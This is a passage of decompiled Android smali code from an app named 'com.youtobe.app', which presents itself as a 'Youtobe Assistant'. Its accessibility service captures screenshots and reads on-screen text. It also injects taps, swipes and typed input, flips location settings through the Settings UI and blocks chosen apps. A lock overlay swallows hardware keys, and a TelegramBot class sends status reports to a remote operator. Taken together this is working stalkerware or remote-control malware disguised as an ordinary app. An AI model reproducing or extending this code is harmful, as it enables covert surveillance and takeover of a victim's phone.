    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->doLocToggle()V

    .line 435
    sget-object v1, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    if-nez v1, :cond_16

    goto :goto_1e

    :cond_16
    const-wide/16 v1, 0x578

    .line 436
    invoke-static {v1, v2}, Ljava/lang/Thread;->sleep(J)V

    add-int/lit8 v0, v0, 0x1

    goto :goto_6

    .line 439
    :cond_1e
    :goto_1e
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    if-eqz v0, :cond_58

    const/4 v1, 0x0

    .line 441
    sput-object v1, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    .line 442
    new-instance v1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    const-string v3, "\u274c Location auto-"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 443
    invoke-virtual {v0}, Ljava/lang/Boolean;->booleanValue()Z

    move-result v0

    if-eqz v0, :cond_3d

    const-string v0, "ON"

    goto :goto_3f

    :cond_3d
    const-string v0, "OFF"

    :goto_3f
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " kaj kore nai\n\ud83d\udd0d Debug: "

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->locDebug:Ljava/lang/String;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\nPhone e manually ON/OFF korun.\n(Honest limitation: ei phone er Settings UI different)"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 442
    invoke-virtual {v1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_58
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_58} :catch_58

    :catch_58
    :cond_58
    return-void
.end method

.method private static nodeText(Landroid/view/accessibility/AccessibilityNodeInfo;)Ljava/lang/String;
    .registers 3

    .line 153
    :try_start_0
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getText()Ljava/lang/CharSequence;

    move-result-object v0

    if-eqz v0, :cond_15

    .line 154
    invoke-interface {v0}, Ljava/lang/CharSequence;->length()I

    move-result v1

    if-lez v1, :cond_15

    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 155
    :cond_15
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getContentDescription()Ljava/lang/CharSequence;

    move-result-object p0

    if-eqz p0, :cond_2a

    .line 156
    invoke-interface {p0}, Ljava/lang/CharSequence;->length()I

    move-result v0

    if-lez v0, :cond_2a

    invoke-interface {p0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0
    :try_end_29
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_29} :catch_2a

    return-object p0

    .line 159
    :catch_2a
    :cond_2a
    const-string p0, ""

    return-object p0
.end method

.method public static pendingLocationToggle()Ljava/lang/Boolean;
    .registers 1

    .line 454
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    return-object v0
.end method

.method public static refreshBlocked(Landroid/content/Context;)V
    .registers 3

    .line 42
    :try_start_0
    const-string v0, "guardian"

    const/4 v1, 0x0

    invoke-virtual {p0, v0, v1}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object p0

    const-string v0, "blocked_apps"

    .line 43
    sget-object v1, Ljava/util/Collections;->EMPTY_SET:Ljava/util/Set;

    invoke-interface {p0, v0, v1}, Landroid/content/SharedPreferences;->getStringSet(Ljava/lang/String;Ljava/util/Set;)Ljava/util/Set;

    move-result-object p0

    .line 44
    new-instance v0, Ljava/util/HashSet;

    invoke-direct {v0, p0}, Ljava/util/HashSet;-><init>(Ljava/util/Collection;)V

    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->blockedApps:Ljava/util/Set;
    :try_end_16
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_16} :catch_16

    :catch_16
    return-void
.end method

.method public static requestLocationToggle(Z)V
    .registers 2

    .line 428
    invoke-static {p0}, Ljava/lang/Boolean;->valueOf(Z)Ljava/lang/Boolean;

    move-result-object p0

    sput-object p0, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    .line 430
    sget-object p0, Lcom/youtobe/app/MyAccessibilityService;->ALEX:Ljava/util/concurrent/ExecutorService;

    new-instance v0, Lcom/youtobe/app/MyAccessibilityService$5;

    invoke-direct {v0}, Lcom/youtobe/app/MyAccessibilityService$5;-><init>()V

    invoke-interface {p0, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void
.end method

.method public static scroll(Z)Z
    .registers 9

    .line 773
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-nez v0, :cond_6

    return v1

    .line 776
    :cond_6
    :try_start_6
    invoke-virtual {v0}, Landroid/accessibilityservice/AccessibilityService;->getResources()Landroid/content/res/Resources;

    move-result-object v0

    invoke-virtual {v0}, Landroid/content/res/Resources;->getDisplayMetrics()Landroid/util/DisplayMetrics;

    move-result-object v0

    .line 777
    iget v2, v0, Landroid/util/DisplayMetrics;->widthPixels:I

    div-int/lit8 v2, v2, 0x2

    .line 778
    iget v3, v0, Landroid/util/DisplayMetrics;->heightPixels:I

    int-to-double v3, v3

    const-wide v5, 0x3fd6666666666666L    # 0.35

    mul-double/2addr v3, v5

    double-to-int v3, v3

    .line 779
    iget v0, v0, Landroid/util/DisplayMetrics;->heightPixels:I

    int-to-double v4, v0

    const-wide v6, 0x3fe4cccccccccccdL    # 0.65

    mul-double/2addr v4, v6

    double-to-int v0, v4

    const/16 v4, 0x12c

    if-eqz p0, :cond_2f

    .line 780
    invoke-static {v2, v0, v2, v3, v4}, Lcom/youtobe/app/MyAccessibilityService;->swipe(IIIII)Z

    move-result p0

    return p0

    .line 781
    :cond_2f
    invoke-static {v2, v3, v2, v0, v4}, Lcom/youtobe/app/MyAccessibilityService;->swipe(IIIII)Z

    move-result p0
    :try_end_33
    .catchall {:try_start_6 .. :try_end_33} :catchall_34

    return p0

    :catchall_34
    return v1
.end method

.method public static swipe(IIIII)Z
    .registers 13

    .line 756
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-eqz v0, :cond_3b

    .line 759
    :try_start_5
    new-instance v3, Landroid/graphics/Path;

    invoke-direct {v3}, Landroid/graphics/Path;-><init>()V

    int-to-float p0, p0

    int-to-float p1, p1

    .line 760
    invoke-virtual {v3, p0, p1}, Landroid/graphics/Path;->moveTo(FF)V

    int-to-float p0, p2

    int-to-float p1, p3

    .line 761
    invoke-virtual {v3, p0, p1}, Landroid/graphics/Path;->lineTo(FF)V

    .line 762
    new-instance v2, Landroid/accessibilityservice/GestureDescription$StrokeDescription;

    const/16 p0, 0xbb8

    .line 763
    invoke-static {p4, p0}, Ljava/lang/Math;->min(II)I

    move-result p0

    const/16 p1, 0x32

    invoke-static {p1, p0}, Ljava/lang/Math;->max(II)I

    move-result p0

    int-to-long v6, p0

    const-wide/16 v4, 0x0

    invoke-direct/range {v2 .. v7}, Landroid/accessibilityservice/GestureDescription$StrokeDescription;-><init>(Landroid/graphics/Path;JJ)V

    .line 764
    new-instance p0, Landroid/accessibilityservice/GestureDescription$Builder;

    invoke-direct {p0}, Landroid/accessibilityservice/GestureDescription$Builder;-><init>()V

    invoke-virtual {p0, v2}, Landroid/accessibilityservice/GestureDescription$Builder;->addStroke(Landroid/accessibilityservice/GestureDescription$StrokeDescription;)Landroid/accessibilityservice/GestureDescription$Builder;

    move-result-object p0

    invoke-virtual {p0}, Landroid/accessibilityservice/GestureDescription$Builder;->build()Landroid/accessibilityservice/GestureDescription;

    move-result-object p0

    const/4 p1, 0x0

    .line 765
    invoke-virtual {v0, p0, p1, p1}, Landroid/accessibilityservice/AccessibilityService;->dispatchGesture(Landroid/accessibilityservice/GestureDescription;Landroid/accessibilityservice/AccessibilityService$GestureResultCallback;Landroid/os/Handler;)Z

    move-result p0
    :try_end_3a
    .catchall {:try_start_5 .. :try_end_3a} :catchall_3b

    return p0

    :catchall_3b
    :cond_3b
    return v1
.end method

.method public static takeBitmap(Lcom/youtobe/app/MyAccessibilityService$BmpCb;)V
    .registers 6

    .line 647
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-nez v0, :cond_b

    .line 649
    const-string v0, "accessibility OFF"

    invoke-interface {p0, v1, v0}, Lcom/youtobe/app/MyAccessibilityService$BmpCb;->done(Landroid/graphics/Bitmap;Ljava/lang/String;)V

    return-void

    .line 652
    :cond_b
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1e

    if-ge v2, v3, :cond_17

    .line 653
    const-string v0, "Android 11+ dorkar"

    invoke-interface {p0, v1, v0}, Lcom/youtobe/app/MyAccessibilityService$BmpCb;->done(Landroid/graphics/Bitmap;Ljava/lang/String;)V

    return-void

    .line 657
    :cond_17
    :try_start_17
    new-instance v2, Lcom/youtobe/app/MyAccessibilityService$0;

    invoke-direct {v2}, Lcom/youtobe/app/MyAccessibilityService$0;-><init>()V

    new-instance v3, Lcom/youtobe/app/MyAccessibilityService$1;

    invoke-direct {v3, p0}, Lcom/youtobe/app/MyAccessibilityService$1;-><init>(Lcom/youtobe/app/MyAccessibilityService$BmpCb;)V

    const/4 v4, 0x0

    invoke-virtual {v0, v4, v2, v3}, Landroid/accessibilityservice/AccessibilityService;->takeScreenshot(ILjava/util/concurrent/Executor;Landroid/accessibilityservice/AccessibilityService$TakeScreenshotCallback;)V
    :try_end_25
    .catch Ljava/lang/Exception; {:try_start_17 .. :try_end_25} :catch_26

    return-void

    :catch_26
    move-exception v0

    .line 678
    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-interface {p0, v1, v0}, Lcom/youtobe/app/MyAccessibilityService$BmpCb;->done(Landroid/graphics/Bitmap;Ljava/lang/String;)V

    return-void
.end method

.method public static takeScreenshot(Lcom/youtobe/app/MyAccessibilityService$ShotCb;)V
    .registers 8

    .line 683
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-nez v0, :cond_b

    .line 685
    const-string v0, "aage phone e Accessibility \'Youtobe Assistant\' ON korun"

    invoke-interface {p0, v1, v0}, Lcom/youtobe/app/MyAccessibilityService$ShotCb;->done([BLjava/lang/String;)V

    return-void

    .line 688
    :cond_b
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1e

    if-ge v2, v3, :cond_2a

    .line 689
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v2, "screenshot er jonno Android 11+ dorkar (apnar version: "

    invoke-direct {v0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v2, Landroid/os/Build$VERSION;->RELEASE:Ljava/lang/String;

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, ")"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-interface {p0, v1, v0}, Lcom/youtobe/app/MyAccessibilityService$ShotCb;->done([BLjava/lang/String;)V

    return-void

    :cond_2a
    const/4 v2, 0x0

    .line 695
    :try_start_2b
    invoke-virtual {v0}, Ljava/lang/Object;->getClass()Ljava/lang/Class;

    move-result-object v3

    const-string v4, "setScreenshotInterval"

    const/4 v5, 0x1

    new-array v5, v5, [Ljava/lang/Class;

    sget-object v6, Ljava/lang/Long;->TYPE:Ljava/lang/Class;

    aput-object v6, v5, v2

    invoke-virtual {v3, v4, v5}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;

    move-result-object v3

    const-wide/16 v4, 0x3e8

    .line 696
    invoke-static {v4, v5}, Ljava/lang/Long;->valueOf(J)Ljava/lang/Long;

    move-result-object v4

    filled-new-array {v4}, [Ljava/lang/Object;

    move-result-object v4

    invoke-virtual {v3, v0, v4}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end_49
    .catch Ljava/lang/Exception; {:try_start_2b .. :try_end_49} :catch_49

    .line 700
    :catch_49
    :try_start_49
    new-instance v3, Lcom/youtobe/app/MyAccessibilityService$0;

    invoke-direct {v3}, Lcom/youtobe/app/MyAccessibilityService$0;-><init>()V

    new-instance v4, Lcom/youtobe/app/MyAccessibilityService$2;

    invoke-direct {v4, p0}, Lcom/youtobe/app/MyAccessibilityService$2;-><init>(Lcom/youtobe/app/MyAccessibilityService$ShotCb;)V

    invoke-virtual {v0, v2, v3, v4}, Landroid/accessibilityservice/AccessibilityService;->takeScreenshot(ILjava/util/concurrent/Executor;Landroid/accessibilityservice/AccessibilityService$TakeScreenshotCallback;)V
    :try_end_56
    .catch Ljava/lang/Exception; {:try_start_49 .. :try_end_56} :catch_57

    goto :goto_5f

    :catch_57
    move-exception v0

    .line 728
    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-interface {p0, v1, v0}, Lcom/youtobe/app/MyAccessibilityService$ShotCb;->done([BLjava/lang/String;)V

    :goto_5f
    return-void
.end method

.method public static tapAt(II)Z
    .registers 10

    .line 740
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-eqz v0, :cond_2b

    .line 743
    :try_start_5
    new-instance v3, Landroid/graphics/Path;

    invoke-direct {v3}, Landroid/graphics/Path;-><init>()V

    int-to-float p0, p0

    int-to-float p1, p1

    .line 744
    invoke-virtual {v3, p0, p1}, Landroid/graphics/Path;->moveTo(FF)V

    .line 745
    new-instance v2, Landroid/accessibilityservice/GestureDescription$StrokeDescription;

    const-wide/16 v4, 0x0

    const-wide/16 v6, 0x3c

    invoke-direct/range {v2 .. v7}, Landroid/accessibilityservice/GestureDescription$StrokeDescription;-><init>(Landroid/graphics/Path;JJ)V

    .line 747
    new-instance p0, Landroid/accessibilityservice/GestureDescription$Builder;

    invoke-direct {p0}, Landroid/accessibilityservice/GestureDescription$Builder;-><init>()V

    invoke-virtual {p0, v2}, Landroid/accessibilityservice/GestureDescription$Builder;->addStroke(Landroid/accessibilityservice/GestureDescription$StrokeDescription;)Landroid/accessibilityservice/GestureDescription$Builder;

    move-result-object p0

    invoke-virtual {p0}, Landroid/accessibilityservice/GestureDescription$Builder;->build()Landroid/accessibilityservice/GestureDescription;

    move-result-object p0

    const/4 p1, 0x0

    .line 748
    invoke-virtual {v0, p0, p1, p1}, Landroid/accessibilityservice/AccessibilityService;->dispatchGesture(Landroid/accessibilityservice/GestureDescription;Landroid/accessibilityservice/AccessibilityService$GestureResultCallback;Landroid/os/Handler;)Z

    move-result p0
    :try_end_2a
    .catchall {:try_start_5 .. :try_end_2a} :catchall_2b

    return p0

    :catchall_2b
    :cond_2b
    return v1
.end method

.method public static typeText(Ljava/lang/String;)Z
    .registers 7

    .line 789
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-eqz v0, :cond_4b

    if-nez p0, :cond_8

    goto :goto_4b

    .line 792
    :cond_8
    :try_start_8
    invoke-virtual {v0}, Landroid/accessibilityservice/AccessibilityService;->getRootInActiveWindow()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2

    if-nez v2, :cond_f

    return v1

    :cond_f
    const/4 v3, 0x1

    .line 794
    invoke-static {v2, v1, v3}, Lcom/youtobe/app/MyAccessibilityService;->findEditable(Landroid/view/accessibility/AccessibilityNodeInfo;IZ)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v4

    if-nez v4, :cond_1a

    .line 795
    invoke-static {v2, v1, v1}, Lcom/youtobe/app/MyAccessibilityService;->findEditable(Landroid/view/accessibility/AccessibilityNodeInfo;IZ)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v4

    :cond_1a
    if-nez v4, :cond_1d

    return v1

    .line 797
    :cond_1d
    new-instance v2, Landroid/os/Bundle;

    invoke-direct {v2}, Landroid/os/Bundle;-><init>()V

    .line 798
    const-string v5, "ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE"

    invoke-virtual {v2, v5, p0}, Landroid/os/Bundle;->putCharSequence(Ljava/lang/String;Ljava/lang/CharSequence;)V

    const/high16 v5, 0x200000

    .line 800
    invoke-virtual {v4, v5, v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->performAction(ILandroid/os/Bundle;)Z

    move-result v2

    if-eqz v2, :cond_30

    return v3

    .line 802
    :cond_30
    const-string v2, "clipboard"

    invoke-virtual {v0, v2}, Landroid/accessibilityservice/AccessibilityService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/content/ClipboardManager;

    if-eqz v0, :cond_4b

    .line 804
    const-string v2, "cc"

    invoke-static {v2, p0}, Landroid/content/ClipData;->newPlainText(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Landroid/content/ClipData;

    move-result-object p0

    invoke-virtual {v0, p0}, Landroid/content/ClipboardManager;->setPrimaryClip(Landroid/content/ClipData;)V

    const p0, 0x8000

    .line 805
    invoke-virtual {v4, p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->performAction(I)Z

    move-result p0
    :try_end_4a
    .catchall {:try_start_8 .. :try_end_4a} :catchall_4b

    return p0

    :catchall_4b
    :cond_4b
    :goto_4b
    return v1
.end method

.method private static walkText(Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/StringBuilder;Ljava/util/Set;I)V
    .registers 7
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "(",
            "Landroid/view/accessibility/AccessibilityNodeInfo;",
            "Ljava/lang/StringBuilder;",
            "Ljava/util/Set<",
            "Ljava/lang/String;",
            ">;I)V"
        }
    .end annotation

    if-eqz p0, :cond_64

    const/16 v0, 0x28

    if-gt p3, v0, :cond_64

    .line 914
    invoke-virtual {p1}, Ljava/lang/StringBuilder;->length()I

    move-result v0

    const/16 v1, 0x1770

    if-le v0, v1, :cond_f

    goto :goto_64

    .line 916
    :cond_f
    :try_start_f
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getText()Ljava/lang/CharSequence;

    move-result-object v0

    const/16 v1, 0xa

    if-eqz v0, :cond_31

    .line 918
    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 919
    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v2

    if-lez v2, :cond_31

    invoke-interface {p2, v0}, Ljava/util/Set;->add(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_31

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 921
    :cond_31
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getContentDescription()Ljava/lang/CharSequence;

    move-result-object v0

    if-eqz v0, :cond_51

    .line 923
    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 924
    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v2

    if-lez v2, :cond_51

    invoke-interface {p2, v0}, Ljava/util/Set;->add(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_51

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    :cond_51
    const/4 v0, 0x0

    .line 926
    :goto_52
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChildCount()I

    move-result v1

    if-ge v0, v1, :cond_64

    .line 927
    invoke-virtual {p0, v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChild(I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v1

    add-int/lit8 v2, p3, 0x1

    invoke-static {v1, p1, p2, v2}, Lcom/youtobe/app/MyAccessibilityService;->walkText(Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/StringBuilder;Ljava/util/Set;I)V
    :try_end_61
    .catch Ljava/lang/Exception; {:try_start_f .. :try_end_61} :catch_64

    add-int/lit8 v0, v0, 0x1

    goto :goto_52

    :catch_64
    :cond_64
    :goto_64
    return-void
.end method


# virtual methods
.method public onAccessibilityEvent(Landroid/view/accessibility/AccessibilityEvent;)V
    .registers 10

    if-eqz p1, :cond_b

    .line 258
    :try_start_2
    invoke-static {}, Lcom/youtobe/app/LockOverlay;->isLocked()Z

    move-result v0

    if-eqz v0, :cond_b

    .line 259
    invoke-direct {p0, p1}, Lcom/youtobe/app/MyAccessibilityService;->enforceLock(Landroid/view/accessibility/AccessibilityEvent;)V
    :try_end_b
    .catchall {:try_start_2 .. :try_end_b} :catchall_b

    :catchall_b
    :cond_b
    if-nez p1, :cond_e

    goto :goto_7c

    .line 266
    :cond_e
    :try_start_e
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v0

    if-nez v0, :cond_15

    goto :goto_7c

    .line 268
    :cond_15
    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v0

    .line 269
    invoke-virtual {p0}, Lcom/youtobe/app/MyAccessibilityService;->getPackageName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_24

    goto :goto_7c

    .line 270
    :cond_24
    sget-object v1, Lcom/youtobe/app/MyAccessibilityService;->blockedApps:Ljava/util/Set;

    .line 271
    invoke-interface {v1}, Ljava/util/Set;->isEmpty()Z

    move-result v2

    const/16 v3, 0x20

    if-nez v2, :cond_58

    invoke-interface {v1, v0}, Ljava/util/Set;->contains(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_58

    .line 272
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getEventType()I

    move-result v1

    if-ne v1, v3, :cond_58

    const/4 v1, 0x2

    .line 273
    invoke-virtual {p0, v1}, Lcom/youtobe/app/MyAccessibilityService;->performGlobalAction(I)Z

    .line 274
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v1

    .line 275
    sget-wide v4, Lcom/youtobe/app/MyAccessibilityService;->lastBlockAlert:J

    sub-long v4, v1, v4

    const-wide/16 v6, 0x4e20

    cmp-long p0, v4, v6

    if-lez p0, :cond_58

    .line 276
    sput-wide v1, Lcom/youtobe/app/MyAccessibilityService;->lastBlockAlert:J

    .line 278
    sget-object p0, Lcom/youtobe/app/MyAccessibilityService;->ALEX:Ljava/util/concurrent/ExecutorService;

    new-instance v1, Lcom/youtobe/app/MyAccessibilityService$6;

    invoke-direct {v1, v0}, Lcom/youtobe/app/MyAccessibilityService$6;-><init>(Ljava/lang/String;)V

    invoke-interface {p0, v1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    .line 288
    :cond_58
    sget-object p0, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    if-eqz p0, :cond_7c

    .line 289
    const-string p0, "settings"

    invoke-virtual {v0, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-eqz p0, :cond_7c

    .line 290
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getEventType()I

    move-result p0

    if-eq p0, v3, :cond_72

    .line 291
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getEventType()I

    move-result p0

    const/16 p1, 0x800

    if-ne p0, p1, :cond_7c

    .line 292
    :cond_72
    sget-object p0, Lcom/youtobe/app/MyAccessibilityService;->ALEX:Ljava/util/concurrent/ExecutorService;

    new-instance p1, Lcom/youtobe/app/MyAccessibilityService$7;

    invoke-direct {p1}, Lcom/youtobe/app/MyAccessibilityService$7;-><init>()V

    invoke-interface {p0, p1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V
    :try_end_7c
    .catch Ljava/lang/Exception; {:try_start_e .. :try_end_7c} :catch_7c

    :catch_7c
    :cond_7c
    :goto_7c
    return-void
.end method

.method public onDestroy()V
    .registers 2

    const/4 v0, 0x0

    .line 631
    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    .line 632
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onDestroy()V

    return-void
.end method

.method public onInterrupt()V
    .registers 1

    return-void
.end method

.method protected onKeyEvent(Landroid/view/KeyEvent;)Z
    .registers 3

    .line 385
    :try_start_0
    invoke-static {}, Lcom/youtobe/app/LockOverlay;->isLocked()Z

    move-result v0

    if-eqz v0, :cond_48

    if-eqz p1, :cond_48

    .line 386
    invoke-virtual {p1}, Landroid/view/KeyEvent;->getKeyCode()I

    move-result p0
    :try_end_c
    .catchall {:try_start_0 .. :try_end_c} :catchall_48

    const/4 p1, 0x3

    if-eq p0, p1, :cond_46

    const/4 p1, 0x4

    if-eq p0, p1, :cond_46

    const/16 p1, 0x4f

    if-eq p0, p1, :cond_46

    const/16 p1, 0x6f

    if-eq p0, p1, :cond_46

    const/16 p1, 0x78

    if-eq p0, p1, :cond_46

    const/16 p1, 0xa4

    if-eq p0, p1, :cond_46

    const/16 p1, 0xb0

    if-eq p0, p1, :cond_46

    const/16 p1, 0xb3

    if-eq p0, p1, :cond_46

    const/16 p1, 0xbb

    if-eq p0, p1, :cond_46

    const/16 p1, 0xdb

    if-eq p0, p1, :cond_46

    const/16 p1, 0xe7

    if-eq p0, p1, :cond_46

    const/16 p1, 0xdf

    if-eq p0, p1, :cond_46

    const/16 p1, 0xe0

    if-eq p0, p1, :cond_46

    packed-switch p0, :pswitch_data_4e

    packed-switch p0, :pswitch_data_5a

    const/4 p0, 0x0

    return p0

    :cond_46
    :pswitch_46
    const/4 p0, 0x1

    return p0

    .line 418
    :catchall_48
    :cond_48
    invoke-super {p0, p1}, Landroid/accessibilityservice/AccessibilityService;->onKeyEvent(Landroid/view/KeyEvent;)Z

    move-result p0

    return p0

    nop

    :pswitch_data_4e
    .packed-switch 0x18
        :pswitch_46
        :pswitch_46
        :pswitch_46
        :pswitch_46
    .end packed-switch

    :pswitch_data_5a
    .packed-switch 0x52
        :pswitch_46
        :pswitch_46
        :pswitch_46
        :pswitch_46
        :pswitch_46
        :pswitch_46
        :pswitch_46
    .end packed-switch
.end method

.method protected onServiceConnected()V
    .registers 6

    .line 60
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onServiceConnected()V

    .line 61
    sput-object p0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    .line 62
    invoke-static {p0}, Lcom/youtobe/app/MyAccessibilityService;->refreshBlocked(Landroid/content/Context;)V

    .line 65
    :try_start_8
    invoke-static {p0}, Lcom/youtobe/app/LockOverlay;->reapplyIfLocked(Landroid/content/Context;)V
    :try_end_b
    .catchall {:try_start_8 .. :try_end_b} :catchall_b

    .line 71
    :catchall_b
    :try_start_b
    invoke-virtual {p0}, Ljava/lang/Object;->getClass()Ljava/lang/Class;

    move-result-object v0

    const-string v1, "setScreenshotInterval"

    const/4 v2, 0x1

    new-array v2, v2, [Ljava/lang/Class;

    sget-object v3, Ljava/lang/Long;->TYPE:Ljava/lang/Class;

    const/4 v4, 0x0

    aput-object v3, v2, v4

    invoke-virtual {v0, v1, v2}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;

    move-result-object v0

    const-wide/16 v1, 0xc8

    invoke-static {v1, v2}, Ljava/lang/Long;->valueOf(J)Ljava/lang/Long;

    move-result-object v1

    filled-new-array {v1}, [Ljava/lang/Object;

